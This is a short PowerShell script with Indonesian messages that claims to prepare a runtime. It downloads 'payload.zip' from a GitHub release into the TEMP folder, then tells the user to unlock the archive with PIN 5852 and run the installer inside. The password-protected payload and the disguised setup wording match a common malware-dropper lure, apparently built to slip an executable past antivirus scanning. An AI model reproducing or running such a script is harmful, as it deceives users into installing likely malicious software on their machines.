$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-18.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/kwame-one/peroxy-18/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
